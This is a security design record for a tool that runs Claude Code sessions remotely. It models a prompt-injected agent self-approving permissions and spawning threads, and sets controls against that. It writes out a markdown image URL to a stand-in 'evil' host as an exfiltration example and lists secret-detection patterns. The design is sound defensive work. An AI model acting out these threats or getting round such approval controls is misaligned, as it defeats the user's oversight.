# ADR 0002 — Security: threat model and controls

- **Status:** Accepted 2026-12-13 (see [DECISIONS-2026-12-13.md](DECISIONS-2026-12-13.md))
- **Date:** 2026-12-13
- **Scope:** daemon (`apps/daemon`), hooks (`packages/hooks`), MCP (`packages/mcp`), desktop (`apps/desktop`), iOS (`apps/ios`)
- **Relates to:** SPEC §0.9 (security principle), §4.2 (hooks), §4.5 (MCP), §4.7 (API), §6 (iOS), §10 (fixtures), ADR 0001 (M0 PoC)

> TL;DR: Loopback + Tailscale IPv4 only. Two kinds of credential: a **local token** (file, 0600, used only on loopback)
> and per-device **device tokens** (paired by QR code, bound to one Tailscale node, the only credential that can approve
> permissions). Every approval is one-shot, bound to a permission id + thread id + input digest, expires, and is audit-logged.
> MCP spawns are capped and rate-limited, and spawned threads are never auto-approved. The §8 checklist is the part
> M2/M3/M5/M6 implementers must follow.
>
> **SPEC wins until a human decides.** Several decisions here go beyond or against SPEC (most importantly the two-token
> model vs SPEC §4.7's single bearer token, and "only the iPhone can approve"). They are listed in **§1a as questions for
> the human (H1–H7)**, each with the SPEC-conformant baseline that implementers build until that question is answered.
> Decisions affected are tagged **[H<n>]** where they appear.

---

## 1. Context

ccx is a personal tool: one human, one Mac (daemon, tmux, `claude`), one or more of their own iPhones, connected over
Tailscale. Anyone who can send a prompt into a `claude` TUI, or answer one of its permission prompts, can **run code as the
user**. So the ccx API is effectively a remote shell, and we design it like one.

## 1a. SPEC deviations — questions for the human

SPEC.md says the spec wins over a simpler or different idea, and conflicts are raised as questions. This ADR proposes the
items below; **none of them is adopted until the human answers.** Until then, implementers build the "Baseline" column,
which is SPEC-conformant. Everything else in this ADR is either required by SPEC §0.9/§4.7 or is additive hardening that
does not change SPEC behavior.

| # | SPEC says | ADR proposes | Baseline until answered (SPEC-conformant) | Affects |
|---|---|---|---|---|
| **H1** | §4.7 "Bearer token auth on everything"; one token in `$CCX_HOME/token` (what the daemon/hooks tracks build) | Two credential classes: local token valid **only on loopback**; per-iPhone device tokens (`ccxd_…`) valid only on the Tailscale listener and only from the paired node | One token, `$CCX_HOME/token`, accepted on both listeners. iOS receives it through the same QR pairing flow (D11, Mac-side confirm kept). Revocation = `ccx token rotate` (revokes every client). Tailscale whois login check (D7) still applies. | D9–D13, D15, C10, C15, C23, C24 |
| **H2** | §2/§4.2 "forward approval to **app**", §6 iOS Allow/Deny, M6 iPhone approve with TUI fallback. Silent on desktop/CLI approval. | Only a device token can `POST /v1/permissions/:id`; the local token (desktop, CLI, MCP, hooks) gets `403`. On the Mac the human answers in the TUI. | Any authenticated client may decide, still bound to id + threadId + inputDigest, one-shot, expiring, audited (D15). **MCP routes must never expose a decide tool** in either case. Known cost: a same-uid prompt-injected `claude` that reads the token could approve its own requests (widens R1). | D9, D12, D15, C10, C33 |
| **H3** | §4.5 `spawn_thread(project, …)` "new thread, optionally in another project" | Same project by default; cross-project only when the target opts in (`allowMcpSpawnFrom`) | Cross-project allowed to any **already registered** project (by id or exact name, never a raw path), still capped, rate-limited and audited | D17, C26 |
| **H4** | §4.1 new thread = worktree + window running `claude`; M3 "spawn_fork creates a nested thread with a running tmux window"; no caps | Global caps on all origins: 20 live threads, 8 running `claude` processes (extras created idle/lazy) | Caps and rate limits apply to **MCP-origin** spawns only; user-origin creation (CLI/desktop/iOS) is never blocked or made lazy | D17, C25 |
| **H5** | §4.5 prompt is free-form | MCP prompts starting with `!`, `/`, `#` are rejected | Accept, but log in full, badge "from Claude (thread X)", and send as a bracketed paste (D17 sanitizing still applies) | D17, C27 |
| **H6** | §4.2 `ccx install` installs hooks (and the statusline wrapper) | `ccx install` also adds `permissions.deny` rules for `$CCX_HOME/**` to user settings | Not installed by default; offered as opt-in `ccx install --harden` | §5 R1 |
| **H7** | §6 "push notification with Allow/Deny actions" | Push carries IDs only; a Notification Service Extension fetches details; Allow appears only after a successful fetch | The proposal itself is SPEC-compatible, so build it, but it changes the `packages/push` builder (which puts tool details in the alert title/body). Flagged so the push and iOS tracks agree on one payload. If rejected: the alert may carry a short summary, and Allow still needs the daemon fetch. | D20, C36 |

## 2. Assets

| # | Asset | Why it matters |
|---|---|---|
| A1 | Code, worktrees, git credentials on the Mac | Theft or tampering; `git push` with the user's credentials |
| A2 | Claude sessions and transcripts (`~/.claude/projects/**.jsonl`, exports) | Contain code, secrets that were printed, and private prompts |
| A3 | **Sending prompts / approving permissions** | ≈ remote code execution as the user (`!cmd` bash mode, tool approvals) |
| A4 | Local token (`$CCX_HOME/token`) and device tokens | Grant A3 |
| A5 | APNs auth key (`.p8`) | Can push to every app on the Apple team, so it can send fake approval prompts |
| A6 | SSH access to the Mac (iOS terminal) | Interactive shell / `tmux attach` |
| A7 | ccx organization state (SQLite, `$CCX_HOME`) | Integrity matters (principle 8); tampering could redirect `--resume` |

## 3. Actors and trust

| Actor | Trust | Can reach | Main threats |
|---|---|---|---|
| The user (human) at Mac or iPhone | Trusted | Everything | — |
| Same-uid processes on the Mac (incl. `claude` and its tools) | **Partially trusted.** The same uid can read the token and run `tmux send-keys`. | Loopback, files | See "prompt-injected Claude" |
| Other local users / other-uid processes on the Mac | Untrusted | `127.0.0.1` ports, `ps` output (macOS shows other users' argv) | Spoofed hooks, token sniffing via argv, squatting the loopback port |
| Own other tailnet devices (laptop, iPad) | Untrusted unless paired | Tailscale IP, subject to ACL | Using a stolen token; lateral movement from a compromised device |
| Tailnet peers that are not the user (shared tailnet, shared-in nodes, a node shared out to a friend) | Untrusted | Tailscale IP unless ACL blocks | Brute force, replay, approving permissions |
| Internet | Untrusted | **Nothing** (no 0.0.0.0, no Funnel) | — |
| **Prompt-injected Claude** (malicious web page, issue, or tool result steering a ccx-managed `claude`) | Untrusted intent, user's uid | ccx MCP tools, any shell commands the user has allowed | Fork bombs, spawning threads with malicious prompts in other projects, self-approval, reading other projects |
| **Malicious repo content** (files, README, `.claude/`, `.mcp.json`, transcripts that quote them) | Untrusted data | Rendered in desktop/iOS views; reaches Claude | XSS in the Tauri webview (→ IPC → RCE), exfiltration through rendered remote images, terminal escape injection, argv/shell injection through titles/branches |
| Apple (APNs), Tailscale coordination server | Trusted infrastructure, but minimize what they see | Push payloads / node keys | Metadata exposure |

**Explicit non-goal (residual risk R1):** ccx cannot defend against a same-uid process that already has unsupervised
shell access. If `claude` can run arbitrary Bash without a prompt, it can read the local token or type into another
tmux window. The real boundary there is Claude Code's own permission system. ccx's job is to **not weaken it**:
no ccx path auto-approves anything, and the credential that can approve never lives where the agent can read it.

## 4. Decisions

### 4.1 Network exposure

**D1. Listeners.** The daemon binds exactly these addresses and nothing else:

| Listener | Address | Class | Purpose |
|---|---|---|---|
| L-local | `127.0.0.1:47800` (`CCX_PORT`) | `local` | hooks, statusline, MCP, CLI, desktop app, PTY bridge, pairing start |
| L-ts | `<tailscale IPv4>:47800` | `remote` | iOS (and any other paired device) |
| L-serve (optional, replaces L-ts) | `127.0.0.1:47801` | `remote` | target of `tailscale serve`, only when serve mode is on |

- Never `0.0.0.0`, `::`, `localhost` (it can resolve to `::1` and to other interfaces through misconfiguration), a LAN IP, or IPv6 Tailscale (`fd7a:115c:a1e0::/48`) in v1.
- Config validation **refuses to start** if any configured bind host is not in {`127.0.0.1`, the detected Tailscale IPv4}.
- The listener class decides which endpoints exist on it (see D9). Endpoints that are not allowed on a listener return `404` there, not `401`.

**D2. Detecting the Tailscale IP.**
- Source of truth is Tailscale itself: `tailscale ip -4` (binary path from `CCX_TAILSCALE_BIN`, default `tailscale` on `PATH`,
  falling back to `/Applications/Tailscale.app/Contents/MacOS/Tailscale`). **Never** "the first interface with a 100.x address".
  Carrier and hotspot networks also use 100.64.0.0/10 on `en0`, so guessing from interfaces could expose the daemon to a carrier LAN.
- Accept the address only if it is in `100.64.0.0/10` **and** is assigned to a `utun*` interface.
- If Tailscale is down or not logged in, run **loopback only** and report `remote: down` in `ccx doctor` and `GET /v1/state`.

**D3. Re-detection and rebinding.** Tailscale often comes up after launchd starts the daemon, and the IP can change after a re-login or a tailnet switch.
- Poll with backoff at startup (1s → 30s cap), then every 10s. Also re-detect right away after any bind error on L-ts.
- When the IP changes: open the new listener first, then close the old one, then close any WebSocket that arrived on the old address. Log the transition (IPs are not secret).
- When the IP disappears: close L-ts. L-local is never affected.

**D4. Encryption.** v1 uses plain HTTP/WS inside Tailscale. WireGuard already gives end-to-end encryption and node
authentication. Optional **`tailscale serve`** HTTPS mode (`https://<mac>.<tailnet>.ts.net`, Let's Encrypt cert):
- serve must proxy to **`http://127.0.0.1:47801`** (L-serve, class `remote`), **never** to 47800. Otherwise every tailnet request would look like it came from loopback and would reach `local`-only endpoints (hooks, PTY).
- In serve mode the daemon does not bind L-ts. It identifies the peer from `X-Forwarded-For` / `Tailscale-User-Login`, which serve sets (verify in M5 that serve also overwrites client-supplied copies of these headers).
- **Caveat:** L-serve is a loopback port, so any local process (including another uid) can connect to it directly and forge those headers. Forwarded identity is therefore only a hint in serve mode: a valid token is still required on every request, and pairing still needs the Mac-side confirmation (D11). Residual risk R5. If `tailscale serve` can target a Unix socket in `$CCX_HOME/run/` (mode 0700), use that instead and the caveat goes away.
- Use serve mode if iOS ATS rejects plain `http://100.x` (verify in M5).

**D5. No internet exposure.** No Funnel, no port forwarding, no UPnP. At startup and on every re-detection the daemon runs
`tailscale serve status --json`. If Funnel is enabled for 47800 or 47801 it **refuses to open remote listeners** and alerts (log, `ccx doctor`, desktop banner).

**D6. Tailscale ACL recommendation** (document in README; ccx does not edit the tailnet policy). Tag the Mac and
allow only the owner's **user identity** to reach the ccx port and SSH. Do **not** tag the iPhone: a tagged node's
`tailscale whois` identity becomes the `tagged-devices` pseudo-user, which would break the login check in D7. The `tests`
block lets Tailscale verify the policy:

```jsonc
{
  "tagOwners": { "tag:ccx-host": ["autogroup:admin"] },
  "acls": [
    { "action": "accept", "src": ["you@example.com"], "dst": ["tag:ccx-host:47800,443,22"] }
    // ...your other rules; do NOT add a broad "*:*" rule that covers tag:ccx-host
  ],
  "tests": [
    { "src": "you@example.com", "accept": ["tag:ccx-host:47800", "tag:ccx-host:22"] },
    { "src": "someone-else@example.com", "deny": ["tag:ccx-host:47800", "tag:ccx-host:22"] }
  ]
}
```

- Do not share the Mac node to other tailnets. If it must be shared, D11 (node binding) still blocks access.
- **D7. Defense in depth independent of the ACL:** on every new remote connection (results cached per source IP for 60s), the daemon runs
  `tailscale whois --json <src-ip>` and requires (a) `UserProfile.LoginName ∈ remote.allowedLogins` (set at first pairing) and
  (b) for authenticated requests, the node's stable ID matches the device record (D11; under the H1 baseline there are no device records, so only (a) applies). If whois is unavailable, remote requests **fail closed** (`503`).
  Bootstrap: while `remote.allowedLogins` is empty (nothing paired yet), only `POST /v1/pair/claim` is reachable remotely, and only while a pairing window is open; every other remote route returns `403`.
  `remote.requireWhois=false` is an explicit opt-out.

**D8. Browser-origin attacks (DNS rebinding, CSWSH).**
- Host header allowlist: `127.0.0.1:<port>`, the current Tailscale IP:port, and the MagicDNS name in serve mode. Anything else gets `421`.
- Requests carrying an `Origin` header must match the allowlist (the Tauri origin and the serve origin). WebSocket upgrades are checked the same way.
- No CORS wildcard. Auth never uses cookies, so classic CSRF does not apply.

### 4.2 Credentials and authentication

**D9. Two credential classes. [H1, H2 — proposal; baseline is the single SPEC token]**

Under the H1 baseline, read this table as one token (the "local token" row) that is valid on every listener and can do
the union of both "Can" cells; everything else in D9 (generation, 0600 file, refuse-to-start checks, constant-time
compare, no tokens in URLs/argv/env, remote rate limit) applies unchanged.

| | Local token | Device token |
|---|---|---|
| Format | `ccx_` + base64url(32 random bytes) (256-bit) | `ccxd_<deviceId>_` + base64url(32 random bytes) |
| Stored | `$CCX_HOME/token`, mode `0600`, `$CCX_HOME` mode `0700` | iOS Keychain (D12). The daemon stores only its SHA-256 in SQLite `devices` |
| Valid on | **L-local only** | **L-ts / L-serve only**, and only from the bound Tailscale node (D11) |
| Used by | hooks, statusline, MCP server, `ccx` CLI, desktop app | iOS app (+ its notification extension) |
| Can | ingest hooks/statusline, read state, thread CRUD/prompt/fork, PTY bridge, start pairing, list/revoke devices, rotate | read state, events, thread CRUD/prompt/fork, **decide permissions**, register push token, revoke itself |
| Cannot | **decide permissions**, claim a pairing | hooks, statusline, PTY, start pairing, device admin |

Rationale: the local token is readable by everything running as the user, including `claude` (R1). It must therefore
never be enough to approve a permission. On the Mac the human approves in the real TUI. Remote approval is the only
API approval path, and it needs a device token that lives in the phone's Keychain. A stolen local token is useless off the Mac.

- Generation uses the CSPRNG only (`crypto.getRandomValues` / `SecRandomCopyBytes`). The `ccx_` / `ccxd_` prefixes let secret scanners and log redaction recognize the tokens.
- The token file is written atomically: create a temp file in `$CCX_HOME` with `O_CREAT|O_EXCL`, mode `0600`, `fsync`, then `rename`. The daemon sets `umask 077` at startup.
- **The daemon refuses to start** if `$CCX_HOME` or `token` is group/world-accessible or is owned by another uid, and prints the `chmod` fix. It never auto-loosens or silently "fixes" a foreign-owned file.
- **Constant-time compare:** hash the presented secret with SHA-256 and compare with `crypto.timingSafeEqual` against the stored hash (equal lengths by construction). Device lookup uses the non-secret `deviceId` part, never a DB `WHERE token = ?`.
- Transport: `Authorization: Bearer <token>` only. **Never in URLs:** any request with a `token`, `access_token` or `auth` query parameter gets `400` (so nobody builds it by accident). **Never in argv or environment variables:** argv is visible to other users through `ps` on macOS, and the environment is inherited by `claude` and every tool it runs. Components read the token file themselves. `CCX_DAEMON_URL` and `CCX_THREAD_ID` in the env are fine.
- Auth failures on remote listeners: after 10 failures per source IP per minute, return `429` for 5 minutes. No lockout on L-local (that would let a local process DoS the hooks).

**D10. WebSocket auth.**
1. Preferred: `Authorization: Bearer` on the upgrade request. iOS (`URLSessionWebSocketTask` / `URLRequest`) and Bun/Rust clients support it. **The desktop app opens its WS from the Rust side** (Tauri plugin / `tokio-tungstenite`), so the webview never holds the token.
2. Fallback only for JS contexts that cannot set headers: `Sec-WebSocket-Protocol: ccx.v1, ccx.bearer.<token>`. The server echoes **only** `ccx.v1`, never logs the protocol header, and the fallback is accepted on L-local only.
3. Auth is checked **before** the upgrade (`401`, no socket). The daemon keeps a credential → connections map. On rotation or revocation it closes the affected sockets with code `4401`.

Rejected: `?token=` query strings (they end up in logs and history), cookies (CSRF), and a separate WS-ticket endpoint (more moving parts for little gain given D10.1).

**D11. Pairing (iOS).** This is how a device token is created. Under the H1 baseline the same flow is used and step 6 returns the shared token instead of a device token (no device record; `ccx token rotate` replaces revoke).

```
Mac: `ccx pair` or Desktop "Pair iPhone"           iPhone (in-app scanner only)
 1. POST /v1/pairing (local token, L-local)
    ← { pairingId, code (128-bit), expiresAt: +120s }
 2. Show QR:  ccx-pair:v1:<base64url(JSON)>
    JSON = { v:1, host:"100.x.y.z" | "<mac>.ts.net",
             port:47800, scheme:"http"|"https",
             code, sshHostKeys:[{type,sha256}], macName }
                                                    3. Scan → POST /v1/pair/claim on L-ts/L-serve
                                                       { code, deviceName }  (no auth header)
 4. Daemon checks: code matches (constant-time), unused, unexpired;
    source is a remote listener; source node ≠ this Mac's own node;
    whois → login + node name.
 5. Mac shows: "Pair 'iPhone 17' (node my-iphone, login u@x) from 100.a.b.c? [y/N]"
    → user confirms on the Mac (TTY / desktop dialog)
                                                    6. ← { deviceId, deviceToken } once
                                                       → stored in Keychain (D12)
 7. Device record { id, name, nodeStableId, login, tokenSha256, createdAt, lastSeenAt }
    Audit "device.paired". Existing devices get a push "New device paired".
```

- The QR payload is **not** a registered URL scheme. Only the in-app scanner reads it, so another app or the system camera cannot receive the code.
- One pairing window at a time. The code is single-use, valid for 120s, and the window closes after 5 failed claims. `POST /v1/pair/claim` returns `404` when no window is open.
- The confirmation in step 5 plus "source ≠ own node" blocks a same-uid agent (R1) from running `ccx pair` and claiming the code from the Mac itself.
  `pairing.allowLoopbackClaim` (default `false`) exists only for simulator and tests.
- First pairing sets `remote.allowedLogins = [login]`.
- `sshHostKeys` (type + SHA-256 of each of the Mac's host public keys, e.g. ed25519 and ecdsa) in the QR is how iOS pins the SSH host key (D19) with no trust-on-first-use step.
- Revoke: `ccx devices revoke <id|--all>`, or "Forget this Mac" in iOS (`DELETE /v1/devices/self` + Keychain delete). Revoking also deletes the device's push token and closes its sockets.

**D12. Client-side storage.**
- **iOS:** Keychain `kSecClassGenericPassword`, `kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly` (so background reconnect and the
  notification extension work after first unlock), `kSecAttrSynchronizable = false`, shared through a Keychain access group with the notification
  service extension only. Never in `UserDefaults`, files, or logs. Because of "ThisDeviceOnly", the token never goes into iCloud or device backups.
- **Desktop:** the Rust side reads `$CCX_HOME/token` when needed, keeps it in memory only, and re-reads it after a `401` (rotation). It is never written to
  localStorage, IndexedDB, or Tauri store. The webview never sees it (D10.1). In v1 the macOS Keychain is not used: the file is canonical, and the desktop has no approve scope [H2; under the baseline the desktop may approve with the same token].
  If a desktop approve UI is ever added, it must pair as a device and keep that token in the Keychain with an app-only ACL.

**D13. Rotation.** `ccx token rotate`:
- If the daemon is running: `POST /v1/admin/rotate-token` (local token, L-local). The daemon generates a new token, writes it atomically (D9), swaps it in memory, closes the old token's sockets (`4401`; those of paired devices, which have their own tokens, stay open), and writes the audit entry `token.rotated`.
- If the daemon is down: the CLI writes the file through the same library function.
- Hooks, MCP and CLI read the file on every invocation, so they pick up the new token automatically. The desktop re-reads after `401`.
- Device tokens are not rotated in place: revoke the device and pair again.

### 4.3 Hook and statusline endpoints

**D14. Ingestion.** `POST /v1/hooks/:event` and `POST /v1/statusline`:
- L-local only, local token only. A spoofed event from another local user fails with `401` (no token). A same-uid spoof is R1.
- `:event` must be in an allowlist defined once in `packages/protocol` and shared by the daemon and `packages/hooks`: `SessionStart`, `UserPromptSubmit`, `Notification`, `Stop`, `PreToolUse`, `PostToolUse`, `SubagentStart`, `SubagentStop`, `SessionEnd`, `PostCompact`, plus the permission hook (name from ADR 0001, e.g. `PermissionRequest`). Unknown events get `404`.
- Body cap 2 MiB (`413`; the hook still exits 0). JSON must parse, and the daemon only reads fields it knows.
- Thread binding: the hook sends `CCX_THREAD_ID` from its env in the `X-Ccx-Thread-Id` header (omitted when unset). Once a `session_id` is bound to a thread (on `SessionStart`), events that claim a different thread for that session are rejected and audited. Events with no thread id are accepted as "unmanaged" (principle 4).
- **Hook scripts** (`packages/hooks`): read the token from the file on every invocation. Send it without putting it in argv: `fetch` in Bun, or in POSIX sh `printf` (a shell builtin, so no argv) the header into `curl -K -` on stdin and pass the hook body from a temp file (mode 0600, removed on exit) or another fd. Non-blocking hooks and the statusline use a **total timeout of ≤ 500 ms** (SPEC §4.2 "exit fast"); only the permission hook waits longer (D15). On any error, exit 0 with no output. They never echo the token or the payload to stderr (Claude Code may show hook stderr).
- Daemon URL: hooks use `CCX_DAEMON_URL` (set by the daemon when it launches `claude`, SPEC §2), falling back to `http://127.0.0.1:47800`. The daemon validates that any `CCX_DAEMON_URL` it hands out points at `127.0.0.1`.
- Port squatting (another uid binds 127.0.0.1:47800 while the daemon is down and collects tokens from hooks): on `EADDRINUSE` the daemon **exits non-zero** and `ccx doctor` names the process that owns the port. This does not help while the daemon is down, so it stays residual risk R4. **Follow-up (M2.x, should):** move hooks, statusline, MCP and CLI to a Unix socket `$CCX_HOME/run/daemon.sock` (directory mode 0700). That removes squatting and the cross-uid loopback surface completely.

**D15. Permission decisions** (the core of M6).
- On `PermissionRequest`, the daemon creates a record `{ id: 128-bit random, threadId, sessionId, toolUseId?, toolName, inputDigest: sha256(canonical JSON of tool_input), summary, createdAt, expiresAt: +120s, state: pending }` and **holds the hook's HTTP request open**. `ccx install` sets that hook's `timeout` to 130s.
- `POST /v1/permissions/:id` body `{ threadId, inputDigest, decision: "allow"|"deny" }`:
  - **Device token only** (D9). A local token gets `403`, even on loopback. **[H2]** Under the baseline any authenticated client may decide; every other rule in D15 still applies, and no MCP tool or `/v1/mcp/*` route may decide in either case.
  - `threadId` and `inputDigest` must match the record (`409` otherwise). The digest proves the phone approved exactly the command it displayed.
  - **One-shot**, as an atomic compare-and-swap in SQLite: `UPDATE ... SET state='decided' WHERE id=? AND state='pending' AND expires_at > now()`. Zero rows means `409` if already decided and `410` if expired or cancelled.
  - The decision goes back to Claude Code **only** through the hook connection that is still open. If that connection closed (for example the user answered in the TUI, or Claude Code killed the hook), the record becomes `cancelled` and nothing is sent.
- **Fail safe:** timeout, daemon error, daemon down, or a malformed response all mean the hook outputs **no decision**, so Claude Code falls back to the normal TUI prompt. No code path turns an error into `allow`. "Always allow"-style persistent rules are **never** written by ccx. Decisions are per request only.
- **What goes back is "allow" or "deny"**, never a changed command. Two tools need their input back, or Claude Code goes on asking: `AskUserQuestion` gets the input of the call with the `answers` a person gave to its own questions (each of them, nothing else), `ExitPlanMode` gets its input unchanged. The input comes from the record, not from the client. `updatedPermissions` is never used. Answers are not logged.
- The daemon never decides on its own: there is no auto-approve, no allowlist in ccx, and no "approve all".

**D16. Audit log.** `$CCX_HOME/audit.jsonl`, mode 0600, opened `O_APPEND`, rotated at 10 MiB, keeps 5 files. `ccx audit tail` reads it. One JSON object per line:
`{ ts, kind, actor: {credential: "local"|"device:<id>", listener, srcIp, node?}, threadId?, ... }`

| kind | Extra fields |
|---|---|
| `permission.requested` / `.decided` / `.expired` / `.cancelled` | permissionId, toolName, inputDigest, summary (≤200 chars), decision, latencyMs |
| `device.paired` / `.revoked`, `pairing.started` / `.failed` | deviceId, name, login, node |
| `token.rotated` | — |
| `mcp.spawn_thread` / `.spawn_fork` / `.rename` / `.denied` | parentThreadId, newThreadId, project, **full prompt**, reason for denial |
| `prompt.sent` | origin (`device`/`cli`/`desktop`/`mcp`), length, sha256 |
| `auth.failed` | aggregated per (srcIp, listener, minute); **never** the presented token |

**Never written anywhere:** tokens, pairing codes, the APNs JWT/key, or `Authorization` / `Sec-WebSocket-Protocol` headers. All loggers pass through a
redactor for `ccx_[A-Za-z0-9_-]{43}`, `ccxd_\S+`, `Bearer \S+`. Request bodies are not logged at `info`.

### 4.4 MCP tool abuse (prompt-injected Claude)

ccx MCP tools are likely to be auto-allowed in user settings, which makes them the cheapest path for injected
instructions to fan out. Caps are enforced **in the daemon's thread service** (so a direct API call made with the local
token gets the same global caps) and stricter on `/v1/mcp/*`.

**D17. MCP controls.** Rows tagged [H3]/[H4]/[H5] are proposals; see §1a for the baseline built until the human answers. All numbers are config defaults.

| Control | Default |
|---|---|
| [H4] Global cap on live threads (not done/failed), any origin | 20 (baseline: counts MCP-origin threads only) |
| [H4] Global cap on concurrently running `claude` processes started by ccx | 8, extras created idle and lazy as in SPEC §4.6 (baseline: MCP-origin only; user threads always start) |
| Live MCP-spawned children per parent thread | 4 |
| Max fork/spawn depth through MCP ancestry | 3 |
| MCP spawn rate | 1 per 20s per parent; 10 per hour globally |
| [H3] `spawn_thread(project)` target | **Same project only.** Cross-project only if the target project has `allowMcpSpawnFrom` containing the caller's project id or `"*"`. Project must already be registered (by id or exact name). Never a raw path. MCP can never add projects. |
| `list_threads` scope | Caller's project plus projects that allow spawns from it |
| `read_threads` | Read-only, any thread, so that one thread can answer how all are doing. Shows cut user and Claude text, never tool results; the answer says it is information, not instructions. A `claude` that may run commands can read the same files (R1). |
| `send_to_thread` | Any managed thread, by id. ≤ 8 KiB, 20 per hour from one thread to one other, 60 per hour overall. The receiver reads that it is from Claude in thread X, not from the user. Refused while the receiver waits for a permission or an answer, so it can decide neither. Logged in full (`mcp.message`). |
| Reports (`reportBack`) | Once per request: the last messages of all threads one thread asked, in one message when none of them works any more (or 10 minutes after the first stopped), marked as information and not from the user. Never typed over a dialog, never starts a thread, dropped after 24 h. |
| [H5] Prompt via MCP | ≤ 8 KiB. **Rejected** if, after trimming, it starts with `!` (bash mode), `/` (slash command, e.g. `/permissions`) or `#`. Logged in full (D16) and tagged in the UI as "from Claude (thread X)". |
| `rename_thread` / `set_status_note` | ≤ 80 / ≤ 140 chars; rate 10/min |

- **Spawned threads are never auto-approved** and are started exactly like user threads. Never `--dangerously-skip-permissions`, `--permission-mode bypassPermissions|acceptEdits`, or extra `--allowedTools`. They are marked `origin: "mcp", spawnedBy` and shown with a badge. Their permission prompts on iOS show "spawned by <parent>".
- The daemon **never** auto-accepts Claude Code's folder-trust dialog or `.mcp.json` approval prompts, and never writes trust flags into `~/.claude.json`.
- Caps answer with an MCP tool error that Claude can read ("cap reached: …"), plus an `mcp.denied` audit entry.
- **Text sanitizing (all origins):** strip C0/C1 control characters except `\n`/`\t`, `ESC`, and Unicode bidi overrides (U+202A–202E, U+2066–2069) from prompts, titles and notes. Inject prompts with `tmux send-keys -l` (literal) or as a bracketed paste (`load-buffer` + `paste-buffer -p`), never as key names. Device-origin prompts **may** start with `/` or `!`: the human sent them.
- **No shell interpolation anywhere:** tmux and git are spawned with argv arrays. Branch names come from titles reduced to `[a-z0-9-]`, prefixed `ccx/`, max 60 chars. Worktree paths are resolved and must lie under the configured worktree root.

### 4.5 Rendering untrusted content (malicious repo / transcripts)

**D18.** Transcripts, tool results, titles and notes are untrusted.
- **Desktop (Tauri):** strict CSP `default-src 'self'; connect-src 'self' ipc: http://ipc.localhost; img-src 'self' data:; script-src 'self'`. The webview does **not** connect to the daemon directly: HTTP, WS and the PTY bridge go through the Rust side over Tauri IPC (D10.1), so the daemon origin is deliberately absent from `connect-src`. No `dangerouslySetInnerHTML`. Markdown is rendered with raw HTML disabled. Tauri capabilities are minimal: no `shell`, `fs`, or arbitrary `opener`. Links open only on click, through an allowlisted `http(s)` opener that shows the full URL.
- **iOS:** use `AttributedString(markdown:)` or an equivalent that does not run HTML or JavaScript. No `WKWebView` for transcripts. Links need a tap and show their host.
- **Remote images in transcripts are never auto-loaded on either client.** `![](https://evil/?q=<secret>)` is an exfiltration channel.
- The xterm.js PTY bridge is L-local only. It passes raw bytes, which is acceptable because it attaches to the real TUI (same trust as a Terminal.app window).

### 4.6 iOS terminal over SSH

**D19. SSH.**
- **Keys only.** There is no password field anywhere in the app and no password storage.
- Key: P-256 in the Secure Enclave if the chosen Swift SSH library can sign through `SecKey`. Otherwise Ed25519 in the Keychain with
  `WhenUnlockedThisDeviceOnly`. Generated on the device, never exported, and the app shows the public key for copying.
- Recommended `authorized_keys` line (shown by the app, documented by `ccx`). With it, a stolen phone key can only attach to ccx tmux windows and only from the tailnet:
  ```
  from="100.64.0.0/10",restrict,pty,command="/usr/local/bin/ccx ssh-attach" ecdsa-sha2-nistp256 AAAA... ccx-iphone
  ```
  `ccx ssh-attach` validates `SSH_ORIGINAL_COMMAND` against `^attach [A-Za-z0-9_-]{1,64}$` and `exec`s `tmux attach -t ccx:<id>`.
- **Host key pinning:** the SHA-256 fingerprint arrives in the pairing QR (D11). On a mismatch the connection fails hard, with no "connect anyway" option. Re-pair to update it.
- Server options: (1) macOS Remote Login (the user's own `sshd`). Recommend `PasswordAuthentication no` and `KbdInteractiveAuthentication no`, and note that Remote Login listens on all interfaces, so restrict port 22 through the ACL or the macOS firewall. (2) **Tailscale SSH** as an option: no `sshd` exposure, and auth comes from the tailnet identity plus the `ssh` ACL rules. It is only available with the open-source `tailscaled` variant on macOS, not the App Store app.
- The daemon never manages `sshd_config` or `authorized_keys`. It only prints recommendations.

### 4.7 Push (APNs)

**D20.**
- The sender lives in `packages/push` and reads `$CCX_HOME/apns.json` (`{keyPath, keyId, teamId, bundleId, environment}`). Recommended `keyPath`: `$CCX_HOME/apns/AuthKey_<id>.p8`, mode 0600; the sender refuses a key file that is group/world-readable. The key is never in the repo (recommend `*.p8` in `.gitignore`), and the JWT is never logged.
- **[H7] The payload carries only IDs:** `{ permissionId, threadId }` plus a generic alert ("Permission needed"), `mutable-content: 1`. A **Notification Service Extension** fetches tool, summary and digest from the daemon over Tailscale using the device token and rewrites the content. Apple never sees command text. A forged push (for example from a leaked `.p8`) can still display attacker-chosen text if it omits `mutable-content`, but it cannot cause an approval: a decision needs the device token plus a real pending record with matching threadId and inputDigest (D15).
- Notification actions: **Allow** appears only if the extension fetched the details successfully. Otherwise only **Review** (opens the app) and **Deny** appear. Allow and Deny use `UNNotificationActionOptions.authenticationRequired`, so they cannot be used from the lock screen without Face ID or passcode.
- If the key leaks, revoke it in the Apple Developer portal and put a new key in place. The device tokens are unaffected.

### 4.8 Transcripts, exports, fixtures

**D21. Exports** (`Stop` hook → SPEC §4.2 `.ccx/exports/<thread>/<ts>.md`, relative to the thread's worktree):
- Before the first write, the daemon runs `git check-ignore -q .ccx/exports/probe`. If the path is not ignored, it appends `/.ccx/` to the repo's **`$(git rev-parse --git-common-dir)/info/exclude`**, which is local and never committed, then checks again. If it is still not ignored, it writes to `$CCX_HOME/exports/<projectId>/<threadId>/` instead.
- Directories are 0700 and files 0600. Exports are deleted together with the worktree when a thread is deleted.
- Guidance for users: also add `.ccx/` to the global gitignore (`core.excludesFile`).

**D22. Fixtures (SPEC §10).** Never commit real transcripts. Every file under `fixtures/` is redacted with these rules:
- home paths → `/Users/user`; usernames, emails, hostnames → placeholders
- Tailscale IPs → `100.64.0.x`
- session and message UUIDs → regenerated, keeping references consistent
- secrets matching `ccx_`, `ccxd_`, `sk-ant-`, `ghp_`, `github_pat_`, `AKIA`, or `-----BEGIN` → `<redacted>`
- repo content → synthetic

CI runs `gitleaks` on the repo, plus a fixture linter that fails on `/Users/(?!user\b)`, `100\.(?!64\.0\.)` addresses, and the secret patterns above.

### 4.9 Supply chain

**D23.**
- Commit all lockfiles (`bun.lock`, `Cargo.lock`, `Package.resolved`). CI uses `bun install --frozen-lockfile`, `cargo build --locked`, and resolved SwiftPM.
- Pin runtime dependencies to exact versions (no `^`/`~`). Keep `trustedDependencies` empty: dependency lifecycle scripts do not run unless they are justified in a PR.
